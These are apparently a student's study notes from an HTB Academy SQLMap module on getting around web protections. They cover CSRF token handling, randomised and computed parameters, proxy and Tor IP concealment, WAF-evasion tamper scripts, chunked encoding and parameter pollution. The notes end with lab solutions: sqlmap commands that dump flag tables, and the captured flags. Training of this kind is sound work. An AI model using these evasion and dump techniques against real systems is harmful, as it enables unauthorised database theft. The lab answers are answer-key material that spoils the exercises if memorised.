# Bypassing Web Application Protections

> HTB Academy – CPTS path | Module: SQLMap Essentials | Section: Bypassing Web Application Protections

## 1. Context

- In an **ideal scenario**, no protections exist on the target, so automated exploitation runs cleanly
- Otherwise, expect problems: **anti-CSRF tokens**, **unique/calculated values**, **IP blacklisting**, **WAF/IPS**, **User-Agent blacklisting**
- SQLMap has **built-in mechanisms** to bypass most of these

## 2. Quick Reference: Options

| Option | Bypasses |
|---|---|
| `--csrf-token=PARAM` | Anti-CSRF token requirement |
| `--randomize=PARAM` | Unique-value-per-request requirement |
| `--eval="<python>"` | Calculated/derived parameter values (e.g. hash of another param) |
| `--proxy=URL` | IP blacklisting (single proxy) |
| `--proxy-file=FILE` | IP blacklisting (rotating proxy list) |
| `--tor` | IP blacklisting via Tor network |
| `--check-tor` | Verify Tor is actually being used |
| `--skip-waf` | Skip the WAF detection heuristic (less noise) |
| `--random-agent` | User-Agent blacklisting |
| `--tamper=SCRIPT1,SCRIPT2` | WAF/IPS payload filtering |
| `--list-tampers` | List all available tamper scripts |
| `--chunked` | Keyword-based filtering (splits POST body into chunks) |
| HTTP Parameter Pollution (no single switch — crafted manually) | Keyword-based filtering (splits payload across repeated params) |

## 3. Anti-CSRF Token Bypass

- Many apps require a **valid anti-CSRF token** generated only by actually visiting the page
- Originally meant to stop malicious links tricking logged-in users (e.g. auto-creating an admin account)
- Side effect: it also **blocks naive automation tools**

### `--csrf-token`

- Give it the **token's parameter name**
- SQLMap will **parse each response**, find the fresh token, and use it in the **next request**

```bash
sqlmap -u "http://www.example.com/" --data="id=1&csrf-token=WfF1szMUHhiokx9AHFply5L2xAOfjRkE" --csrf-token="csrf-token"
```

```
POST parameter 'csrf-token' appears to hold anti-CSRF token. Do you want sqlmap to automatically update it in further requests? [y/N] y
```

> 💡 Even **without** specifying `--csrf-token`, if a parameter name contains a common infix (**`csrf`, `xsrf`, `token`**), SQLMap will **auto-detect it and prompt** to update it automatically.

## 4. Unique Value Bypass

- Some apps just require a **unique value** per request in a parameter (no page content parsing needed, unlike CSRF)
- Still effectively blocks naive automation

### `--randomize`

```bash
sqlmap -u "http://www.example.com/?id=1&rp=29125" --randomize=rp --batch -v 5 | grep URI
```

```
URI: http://www.example.com:80/?id=1&rp=99954
URI: http://www.example.com:80/?id=1&rp=87216
URI: http://www.example.com:80/?id=9030&rp=36456
URI: http://www.example.com:80/?id=1%2C.%2C%29%29%27.%2C%22&rp=16689
```

- `rp` gets a **fresh random value** on every single request, while `id` carries the actual injection payloads

## 5. Calculated Parameter Bypass

- Some apps require a parameter to be a **calculated value derived from another** (e.g. `h = MD5(id)`)
- Need to **recompute** the derived value for every injected payload

### `--eval`

- Runs **valid Python code** just before each request is sent

```bash
sqlmap -u "http://www.example.com/?id=1&h=c4ca4238a0b923820dcc509a6f75849b" --eval="import hashlib; h=hashlib.md5(id).hexdigest()" --batch -v 5 | grep URI
```

```
URI: http://www.example.com:80/?id=1&h=c4ca4238a0b923820dcc509a6f75849b
URI: http://www.example.com:80/?id=9061&h=4d7e0d72898ae7ea3593eb5ebf20c744
URI: http://www.example.com:80/?id=1%2C.%2C%27%22.%2C%28.%29&h=620460a56536e2d32fb2f4842ad5a08d
```

- `h` is **recalculated as the MD5 hash of `id`** for every single payload sent

## 6. IP Address Concealing

Used to **hide your IP** or get around an **IP blacklist**.

| Option | Use |
|---|---|
| `--proxy=URL` | Route through **one proxy** |
| `--proxy-file=FILE` | Route through a **list of proxies**, skipping to the next on failure (e.g. if one gets blacklisted) |
| `--tor` | Route through **Tor**; auto-detects the local SOCKS4 proxy (port **9050** or **9150**) |
| `--check-tor` | Confirms Tor is actually active by checking **https://check.torproject.org/** for "Congratulations" |

```bash
# Single proxy
sqlmap -u "<URL>" --proxy="socks4://177.39.187.70:33283"

# Proxy list (auto-rotates on failure)
sqlmap -u "<URL>" --proxy-file=proxies.txt

# Use Tor
sqlmap -u "<URL>" --tor

# Verify Tor is really in use
sqlmap -u "<URL>" --tor --check-tor
```

## 7. WAF Bypass

### How SQLMap detects a WAF

- Sends a **predefined malicious-looking payload** on a **non-existent parameter** (e.g. `?pfov=...`) as an initial test
- A **substantial response change** compared to normal = sign of a WAF/protection
- Example: **ModSecurity** often returns **`406 - Not Acceptable`**

### Identifying the specific WAF

- Uses the third-party library **identYwaf**
- Contains signatures for **80 different WAF solutions**

### Skipping the check

```bash
sqlmap -u "<URL>" --skip-waf
```

- Use `--skip-waf` to **skip this heuristic test** entirely → **less noise** (useful if you already know there's no WAF, or want to avoid triggering extra detection)

## 8. User-Agent Blacklisting Bypass

- If you get **immediate 5XX errors** from the start of a scan, suspect **User-Agent blacklisting**
- Default SQLMap UA (`sqlmap/1.4.9 (http://sqlmap.org)`) is a **known signature** many WAFs block

### Fix

```bash
sqlmap -u "<URL>" --random-agent
```

- Picks a **random real browser UA** from a large built-in pool

> ⚠️ **Note:** If *any* protection is detected, expect **other protections too** — modern defenses evolve constantly, narrowing the attacker's room to maneuver.

## 9. Tamper Scripts

- **Python scripts** that modify the request **just before sending**, mainly to **bypass WAF/IPS**
- Common example: replace `>` with `NOT BETWEEN 0 AND #`, and `=` with `BETWEEN # AND #` → bypasses primitive **XSS-focused filters** for SQLi purposes

### Chaining tamper scripts

```bash
sqlmap -u "<URL>" --tamper=between,randomcase
```

- Scripts run in a **predefined priority order** (not the order you list them) to avoid conflicts
  - Some scripts **modify SQL syntax** (e.g. `ifnull2ifisnull`)
  - Others **don't care about content** (e.g. `appendnullbyte`)

### Notable tamper scripts

| Script | Effect |
|---|---|
| `0eunion` | Replaces `UNION` with `0eUNION` |
| `base64encode` | Base64-encodes the whole payload |
| `between` | `>` → `NOT BETWEEN 0 AND #`, `=` → `BETWEEN # AND #` |
| `commalesslimit` | MySQL `LIMIT M, N` → `LIMIT N OFFSET M` |
| `equaltolike` | `=` → `LIKE` |
| `halfversionedmorekeywords` | Adds MySQL versioned comment before each keyword |
| `modsecurityversioned` | Wraps whole query in a MySQL versioned comment |
| `modsecurityzeroversioned` | Wraps whole query in a MySQL zero-versioned comment |
| `percentage` | Adds `%` before each character (e.g. `SELECT` → `%S%E%L%E%C%T`) |
| `plus2concat` | `+` → MSSQL `CONCAT()` |
| `randomcase` | Randomizes keyword case (e.g. `SELECT` → `SEleCt`) |
| `space2comment` | Space → `/**/` comment |
| `space2dash` | Space → `--` + random string + newline |
| `space2hash` | Space → `#` + random string + newline (MySQL) |
| `space2mssqlblank` | Space → random valid blank char (MSSQL) |
| `space2plus` | Space → `+` |
| `space2randomblank` | Space → random valid blank char |
| `symboliclogical` | `AND`/`OR` → `&&` / `||` |
| `versionedkeywords` | Wraps each non-function keyword in a MySQL versioned comment |
| `versionedmorekeywords` | Wraps each keyword in a MySQL versioned comment |

### Listing all tamper scripts

```bash
sqlmap --list-tampers
```

- Custom tamper scripts can also be written, e.g. for **second-order SQLi**

## 10. Miscellaneous Bypasses

### Chunked transfer encoding (`--chunked`)

```bash
sqlmap -u "<URL>" --data="id=1" --chunked
```

- Splits the **POST body into "chunks"**
- Blacklisted SQL keywords get **split across chunk boundaries**, letting them pass undetected

### HTTP Parameter Pollution (HPP)

- Splits the payload across **multiple same-named parameters**:
  ```
  ?id=1&id=UNION&id=SELECT&id=username,password&id=FROM&id=users...
  ```
- Works when the target platform **concatenates repeated parameter values** (e.g. **ASP/ASP.NET**)
- Not a single dedicated switch — crafted as part of the **request structure** itself

## 11. Key Takeaways

- **CSRF tokens** → `--csrf-token` (auto-parses and refreshes per request)
- **Unique-value params** → `--randomize`
- **Calculated/derived params** → `--eval` with Python
- **IP blacklisting** → `--proxy`, `--proxy-file`, or `--tor` (+ `--check-tor` to confirm)
- **WAF detection** happens automatically via a dummy payload on a fake parameter; `--skip-waf` turns it off
- **User-Agent blacklisting** → `--random-agent`
- **Tamper scripts** (`--tamper`) rewrite payload syntax to dodge WAF/IPS filtering — run in **priority order**, chainable
- **Chunked encoding** and **HTTP Parameter Pollution** split payloads to evade **keyword-based filtering**
- If one protection is found, **expect layered defenses** — plan for combining several bypass techniques

## 12. Command Cheat Sheet

```bash
# CSRF token auto-handling
sqlmap -u "<URL>" --data="id=1&csrf-token=<token>" --csrf-token="csrf-token"

# Randomize a parameter per request
sqlmap -u "<URL>" --randomize=rp

# Calculated parameter (Python eval)
sqlmap -u "<URL>" --eval="import hashlib; h=hashlib.md5(id).hexdigest()"

# Single proxy
sqlmap -u "<URL>" --proxy="socks4://177.39.187.70:33283"

# Proxy list
sqlmap -u "<URL>" --proxy-file=proxies.txt

# Tor + verify
sqlmap -u "<URL>" --tor --check-tor

# Skip WAF detection heuristic
sqlmap -u "<URL>" --skip-waf

# Random User-Agent
sqlmap -u "<URL>" --random-agent

# Chain tamper scripts
sqlmap -u "<URL>" --tamper=between,randomcase

# List all tamper scripts
sqlmap --list-tampers

# Chunked transfer encoding
sqlmap -u "<URL>" --data="id=1" --chunked
```

## 13. Troubleshooting Flowchart (Mental Checklist)

1. **Immediate 5XX errors** → try `--random-agent` first
2. **406 or odd response on first test** → likely a **WAF** (e.g. ModSecurity) → try `--tamper` scripts, or `--skip-waf` if you want to bypass the test itself
3. **Form has a hidden token field** → use `--csrf-token=<param>`
4. **A parameter must be unique per request** → `--randomize=<param>`
5. **A parameter is derived from another (e.g. a hash)** → `--eval`
6. **IP getting blocked mid-scan** → `--proxy-file` or `--tor`
7. **Keyword-based filtering suspected** → `--tamper`, `--chunked`, or manual HPP

## 14. To Revisit / Practice

- [ ] Run `sqlmap --list-tampers` and read through the full list
- [ ] Set up a lab form with a CSRF token and practice `--csrf-token`
- [ ] Practice `--randomize` on a dummy parameter and watch the `-v 5 | grep URI` output
- [ ] Write a simple `--eval` script for a different hash type (e.g. SHA1)
- [ ] Configure Tor locally and confirm with `--check-tor`
- [ ] Trigger a WAF in a lab (e.g. ModSecurity) and compare results with/without `--tamper=between,randomcase`
- [ ] Research how to manually craft an HTTP Parameter Pollution payload for a non-SQLMap tool
- [ ] Try `--chunked` against a target that filters specific SQL keywords in the POST body
  
Question 1
What's the contents of table flag8? (Case #8)
> sqlmap 'http://154.57.164.71:32075/case8.php' \
  --compressed \
  -X POST \
  -H 'User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:158.0) Gecko/20100101 Firefox/158.0' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'Cookie: PHPSESSID=47j3mit7n5nhliqef0jqmeb886' \
  --data-raw 'id=1&t0ken=hyGR6KuF6W30FEeVXEvAeM2Ivqy5O5GbGOOUG7FH11c' \
  --csrf-token="t0ken" \
  --batch --dump -T flag8

Answer : HTB{y0u_h4v3_b33n_c5rf_70k3n1z3d}

Question 2
What's the contents of table flag9? (Case #9)
> sqlmap 'http://154.57.164.71:32075/case9.php?id=1&uid=4071216550'   --compressed   -H 'User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:158.0) Gecko/20100101 Firefox/158.0'   -H 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8'   -H 'Accept-Language: en-US,en;q=0.9'   -H 'Accept-Encoding: gzip, deflate'   -H 'Connection: keep-alive'   -H 'Referer: http://154.57.164.71:32075/case9.php'   -H 'Cookie: PHPSESSID=47j3mit7n5nhliqef0jqmeb886'   -H 'Upgrade-Insecure-Requests: 1'   -H 'Priority: u=0, i' --randomize=uid --batch --dump -T flag9

Answer  :  HTB{700_much_r4nd0mn355_f0r_my_74573} 

Question 3
What's the contents of table flag10? (Case #10)
> sqlmap 'http://154.57.164.71:32075/case10.php'   --compressed   -X POST   -H 'User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:158.0) Gecko/20100101 Firefox/158.0'   -H 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8'   -H 'Accept-Language: en-US,en;q=0.9'   -H 'Accept-Encoding: gzip, deflate'   -H 'Content-Type: application/x-www-form-urlencoded'   -H 'Origin: http://154.57.164.71:32075'   -H 'Connection: keep-alive'   -H 'Referer: http://154.57.164.71:32075/case10.php'   -H 'Cookie: PHPSESSID=47j3mit7n5nhliqef0jqmeb886'   -H 'Upgrade-Insecure-Requests: 1'   -H 'Priority: u=0, i'   --data-raw 'id=1' --batch --dump -T flag10

Answer : HTB{y37_4n07h3r_r4nd0m1z3}

Question 4
What's the contents of table flag11? (Case #11)
> sqlmap 'http://154.57.164.71:32075/case11.php?id=1'   --compressed   -H 'User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:158.0) Gecko/20100101 Firefox/158.0'   -H 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8'   -H 'Accept-Language: en-US,en;q=0.9'   -H 'Accept-Encoding: gzip, deflate'   -H 'Connection: keep-alive'   -H 'Referer: http://154.57.164.71:32075/case11.php'   -H 'Cookie: PHPSESSID=47j3mit7n5nhliqef0jqmeb886'   -H 'Upgrade-Insecure-Requests: 1'   -H 'Priority: u=0, i' --batch --dump -T flag11 --tamper=least.py,greatest.py
 
answer : HTB{5p3c14l_ch4r5_n0_m0r3}